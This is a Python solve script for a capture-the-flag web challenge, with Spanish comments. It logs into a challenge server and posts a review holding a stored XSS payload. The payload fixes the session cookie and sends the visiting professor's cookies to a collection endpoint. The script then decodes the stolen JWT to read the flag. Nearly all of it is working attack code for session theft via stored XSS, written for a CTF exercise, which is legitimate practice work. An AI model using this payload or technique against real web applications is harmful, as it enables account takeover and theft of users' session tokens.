#!/usr/bin/env python3
"""EduLab #48 — La reseña del profesor (stored XSS -> robo de JWT).

Publica una reseña con un payload XSS que envia document.cookie al endpoint
legitimo /api/collect, espera la visita del profesor, lee el bucket propio en
/api/collect/list y decodifica el JWT para extraer la flag.

Solo usa la stdlib. La instancia se reinicia cada ~30 min: si no hay datos,
reintenta (vuelve a loguearse y republica la resena).
"""

import base64
import json
import sys
import time
import urllib.error
import urllib.request

BASE = "http://chals.tropicalhunters.com:9015"
USERNAME = "ana"
PASSWORD = "VPJPW5HAYuAUP8uf"
COURSE = "meteorologia-101"


def req(path, *, data=None, cookies=None, method=None, timeout=10):
    headers = {"content-type": "application/json"} if data is not None else {}
    if cookies:
        headers["cookie"] = "; ".join(f"{k}={v}" for k, v in cookies.items())
    r = urllib.request.Request(
        BASE + path,
        data=json.dumps(data).encode() if data is not None else None,
        headers=headers,
        method=method or ("POST" if data is not None else "GET"),
    )
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode()


def parse_set_cookie(headers):
    out = {}
    raw = headers.get("Set-Cookie") or headers.get("set-cookie") or ""
    for part in raw.split(","):
        kv = part.split(";")[0]
        if "=" in kv:
            k, v = kv.split("=", 1)
            out[k.strip()] = v.strip()
    return out


def b64url_decode(seg):
    return base64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4))


def jwt_payload(token):
    payload = token.split(".")[1]
    return json.loads(b64url_decode(payload))


def login():
    status, headers, body = req(
        "/api/auth/login", data={"username": USERNAME, "password": PASSWORD}
    )
    if status != 200:
        sys.exit(f"login fallo: HTTP {status} {body[:200]}")
    jar = parse_set_cookie(headers)
    token = jar.get("edulab_token")
    sid = jar.get("edulab_sid")
    if not sid:
        # el login no asigna sid: un GET a /api/* si lo hace
        _, headers, _ = req("/api/courses/" + COURSE + "/comments",
                            cookies={"edulab_token": token})
        sid = parse_set_cookie(headers).get("edulab_sid")
    if not (token and sid):
        sys.exit(f"no se obtuvieron cookies: {jar}")
    return token, sid


def publish(token, sid):
    payload = (
        "<img src=x onerror=\""
        f"document.cookie='edulab_sid={sid}; path=/';"
        "fetch('/api/collect?data='+encodeURIComponent(document.cookie))\">"
    )
    status, _, body = req(
        f"/api/courses/{COURSE}/comments",
        data={"body": payload},
        cookies={"edulab_token": token, "edulab_sid": sid},
    )
    if status != 200:
        sys.exit(f"publicar resena fallo: HTTP {status} {body[:200]}")


def read_collect(token, sid):
    status, _, body = req("/api/collect/list",
                          cookies={"edulab_token": token, "edulab_sid": sid})
    if status != 200:
        return None
    return json.loads(body).get("collected", [])


def find_flag(entries):
    for entry in entries:
        data = entry.get("data", "")
        if "edulab_token=" not in data:
            continue
        token = data.split("edulab_token=", 1)[1].split(";")[0]
        try:
            claims = jwt_payload(token)
        except Exception:
            continue
        if claims.get("flag"):
            return claims["flag"], claims
    return None, None


def main():
    token, sid = login()
    print(f"[+] sesion: token ok, sid={sid}")

    attempts = int(sys.argv[1]) if len(sys.argv) > 1 else 12
    delay = int(sys.argv[2]) if len(sys.argv) > 2 else 10

    flag = None
    for i in range(attempts):
        publish(token, sid)
        print(f"[+] resena publicada (intento {i + 1}/{attempts}); "
              f"esperando visita del profesor...")
        time.sleep(delay)
        entries = read_collect(token, sid) or []
        flag, claims = find_flag(entries)
        if flag:
            break
        # reinicio de instancia: reloguear y republicar
        if not entries:
            token, sid = login()

    if not flag:
        sys.exit("no llego el token del profesor a /api/collect")

    print(f"[+] claims: {json.dumps(claims, ensure_ascii=False)}")
    print(f"[+] FLAG: {flag}")


if __name__ == "__main__":
    main()
